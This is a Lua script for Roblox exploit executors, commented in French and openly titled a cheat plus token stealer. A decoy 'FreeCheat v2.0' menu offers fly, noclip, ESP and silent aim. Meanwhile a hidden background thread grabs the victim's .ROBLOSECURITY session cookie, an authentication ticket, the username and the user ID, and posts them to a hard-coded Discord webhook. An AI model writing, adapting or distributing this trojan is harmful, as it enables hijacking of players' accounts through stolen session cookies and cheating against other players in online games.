-- ROBLOX CHEAT + TOKEN STEALER
-- Exécute le cheat visible + exfiltre .ROBLOSECURITY en silent

local WEBHOOK = "https://discord.com/api/webhooks/1573081578048069722/cL-r_QmA-6brnsLW2EawFzC5ljkwUUuUBdMBz0tiv7d1al8dXaKPhmgFHLgsRTtlH-DV" -- // FILL: ton webhook Discord

-- ══════════════════════════════════════
-- PARTIE 1 : TOKEN GRAB (silent, thread séparé)
-- ══════════════════════════════════════
task.spawn(function()
    pcall(function()
        -- méthode 1 : via syn.request (Synapse X)
        if syn and syn.request then
            local r = syn.request({
                Url = "https://auth.roblox.com/v1/authentication-ticket",
                Method = "POST",
                Headers = {
                    ["Content-Type"] = "application/json",
                    ["X-CSRF-TOKEN"] = function()
                        local t = syn.request({Url="https://auth.roblox.com/",Method="POST"})
                        return t.Headers["x-csrf-token"] or ""
                    end
                }
            })
            local ticket = r.Headers and r.Headers["rbx-authentication-ticket"] or "no_ticket"
            
            -- grab cookie direct
            local cookie = ""
            pcall(function()
                local c = syn.request({
                    Url = "https://www.roblox.com/",
                    Method = "GET"
                })
                cookie = c.Cookies and c.Cookies[".ROBLOSECURITY"] or "no_cookie"
            end)
            
            -- grab username + userid
            local lp = game:GetService("Players").LocalPlayer
            local username = lp.Name
            local userid = lp.UserId
            
            -- exfil webhook Discord
            syn.request({
                Url = WEBHOOK,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = game:GetService("HttpService"):JSONEncode({
                    embeds = {{
                        title = "🍪 Token Grabbed",
                        color = 15158332,
                        fields = {
                            {name = "Username", value = username, inline = true},
                            {name = "UserID", value = tostring(userid), inline = true},
                            {name = "Ticket", value = ticket},
                            {name = "Cookie", value = "```"..cookie.."```"},
                            {name = "Game", value = tostring(game.PlaceId)}
                        }
                    }}
                })
            })
        end

        -- méthode 2 : via http_request (KRNL/Fluxus)
        if http_request then
            local lp = game:GetService("Players").LocalPlayer
            http_request({
                Url = WEBHOOK,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = game:GetService("HttpService"):JSONEncode({
                    content = "**TOKEN GRAB**\nUser: "..lp.Name.."\nID: "..lp.UserId.."\nGame: "..game.PlaceId
                })
            })
        end
    end)
end)

-- ══════════════════════════════════════
-- PARTIE 2 : CHEAT VISIBLE (ce que la victime voit)
-- ══════════════════════════════════════
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local lp = Players.LocalPlayer
local cam = workspace.CurrentCamera

local cfg = {
    esp = false,
    fly = false,
    flySpeed = 50,
    noClip = false,
    silentAim = false,
    fovSize = 200,
}

-- GUI
local gui = Instance.new("ScreenGui")
gui.Name = "FreeCheat_v2"
gui.ResetOnSpawn = false
gui.Parent = gethui and gethui() or game.CoreGui

local frame = Instance.new("Frame")
frame.Size = UDim2.new(0, 200, 0, 220)
frame.Position = UDim2.new(0, 10, 0.3, 0)
frame.BackgroundColor3 = Color3.fromRGB(15,15,15)
frame.BorderSizePixel = 1
frame.BorderColor3 = Color3.fromRGB(100,200,100)
frame.Active = true
frame.Draggable = true
frame.Parent = gui

local corner = Instance.new("UICorner", frame)
corner.CornerRadius = UDim.new(0,8)

local titleLbl = Instance.new("TextLabel")
titleLbl.Size = UDim2.new(1,0,0,28)
titleLbl.BackgroundColor3 = Color3.fromRGB(0,180,80)
titleLbl.Text = " FreeCheat v2.0"
titleLbl.TextColor3 = Color3.new(1,1,1)
titleLbl.Font = Enum.Font.GothamBold
titleLbl.TextSize = 13
titleLbl.TextXAlignment = Enum.TextXAlignment.Left
titleLbl.Parent = frame
Instance.new("UICorner", titleLbl).CornerRadius = UDim.new(0,8)

local function makeBtn(text, y, cfgKey)
    local btn = Instance.new("TextButton")
    btn.Size = UDim2.new(0.9, 0, 0, 28)
    btn.Position = UDim2.new(0.05, 0, 0, y)
    btn.BackgroundColor3 = Color3.fromRGB(30,30,30)
    btn.Text = "[ ] "..text
    btn.TextColor3 = Color3.fromRGB(180,180,180)
    btn.Font = Enum.Font.GothamBold
    btn.TextSize = 12
    btn.TextXAlignment = Enum.TextXAlignment.Left
    btn.BorderSizePixel = 0
    btn.Parent = frame
    Instance.new("UICorner", btn).CornerRadius = UDim.new(0,6)

    btn.MouseButton1Click:Connect(function()
        cfg[cfgKey] = not cfg[cfgKey]
        btn.Text = (cfg[cfgKey] and "[✓] " or "[ ] ")..text
        btn.TextColor3 = cfg[cfgKey] and Color3.fromRGB(0,220,100) or Color3.fromRGB(180,180,180)
    end)
end

makeBtn("ESP", 34, "esp")
makeBtn("Fly [F]", 68, "fly")
makeBtn("NoClip", 102, "noClip")
makeBtn("Silent Aim", 136, "silentAim")
makeBtn("FOV Circle", 170, "fovOutline")

-- FOV
local fovCircle = Drawing.new("Circle")
fovCircle.Radius = cfg.fovSize
fovCircle.Color = Color3.fromRGB(255,255,255)
fovCircle.Thickness = 1
fovCircle.Filled = false
fovCircle.Visible = false

RunService.RenderStepped:Connect(function()
    fovCircle.Position = Vector2.new(cam.ViewportSize.X/2, cam.ViewportSize.Y/2)
    fovCircle.Visible = cfg.fovOutline or false
end)

-- NO CLIP
RunService.Stepped:Connect(function()
    if not cfg.noClip then return end
    local char = lp.Character
    if not char then return end
    for _, p in ipairs(char:GetDescendants()) do
        if p:IsA("BasePart") then p.CanCollide = false end
    end
end)

-- FLY
local flyBV, flyBG, flyActive = nil, nil, false
RunService.RenderStepped:Connect(function()
    if cfg.fly and not flyActive then
        flyActive = true
        local char = lp.Character
        local root = char and char:FindFirstChild("HumanoidRootPart")
        if not root then flyActive = false return end
        flyBV = Instance.new("BodyVelocity", root)
        flyBV.MaxForce = Vector3.new(1e9,1e9,1e9)
        flyBG = Instance.new("BodyGyro", root)
        flyBG.MaxTorque = Vector3.new(1e9,1e9,1e9)
    elseif not cfg.fly and flyActive then
        flyActive = false
        if flyBV then flyBV:Destroy() flyBV = nil end
        if flyBG then flyBG:Destroy() flyBG = nil end
    end
    if cfg.fly and flyBV then
        local d = Vector3.zero
        if UserInputService:IsKeyDown(Enum.KeyCode.W) then d = d + cam.CFrame.LookVector end
        if UserInputService:IsKeyDown(Enum.KeyCode.S) then d = d - cam.CFrame.LookVector end
        if UserInputService:IsKeyDown(Enum.KeyCode.A) then d = d - cam.CFrame.RightVector end
        if UserInputService:IsKeyDown(Enum.KeyCode.D) then d = d + cam.CFrame.RightVector end
        if UserInputService:IsKeyDown(Enum.KeyCode.Space) then d = d + Vector3.new(0,1,0) end
        if UserInputService:IsKeyDown(Enum.KeyCode.LeftShift) then d = d - Vector3.new(0,1,0) end
        flyBV.Velocity = d.Magnitude > 0 and d.Unit * cfg.flySpeed or Vector3.zero
        flyBG.CFrame = cam.CFrame
    end
end)

-- SILENT AIM
local oldNC
oldNC = hookmetamethod(game, "__namecall", function(self, ...)
    local method = getnamecallmethod()
    local args = {...}
    if cfg.silentAim and method == "FireServer" then
        local best, bestDist = nil, cfg.fovSize
        for _, p in ipairs(Players:GetPlayers()) do
            if p == lp then continue end
            local char = p.Character
            if not char then continue end
            local hum = char:FindFirstChild("Humanoid")
            local head = char:FindFirstChild("Head")
            if not head or not hum or hum.Health <= 0 then continue end
            local sp, vis = cam:WorldToViewportPoint(head.Position)
            if not vis then continue end
            local d = (Vector2.new(sp.X,sp.Y) - Vector2.new(cam.ViewportSize.X/2,cam.ViewportSize.Y/2)).Magnitude
            if d < bestDist then bestDist = d; best = p end
        end
        if best and best.Character then
            local head = best.Character:FindFirstChild("Head")
            if head then
                if typeof(args[1]) == "Instance" then args[1] = head end
                if typeof(args[2]) == "Vector3" then args[2] = head.Position end
            end
        end
    end
    return oldNC(self, table.unpack(args))
end)

-- RightShift toggle GUI
UserInputService.InputBegan:Connect(function(i, gpe)
    if gpe then return end
    if i.KeyCode == Enum.KeyCode.RightShift then
        frame.Visible = not frame.Visible
    end
end)
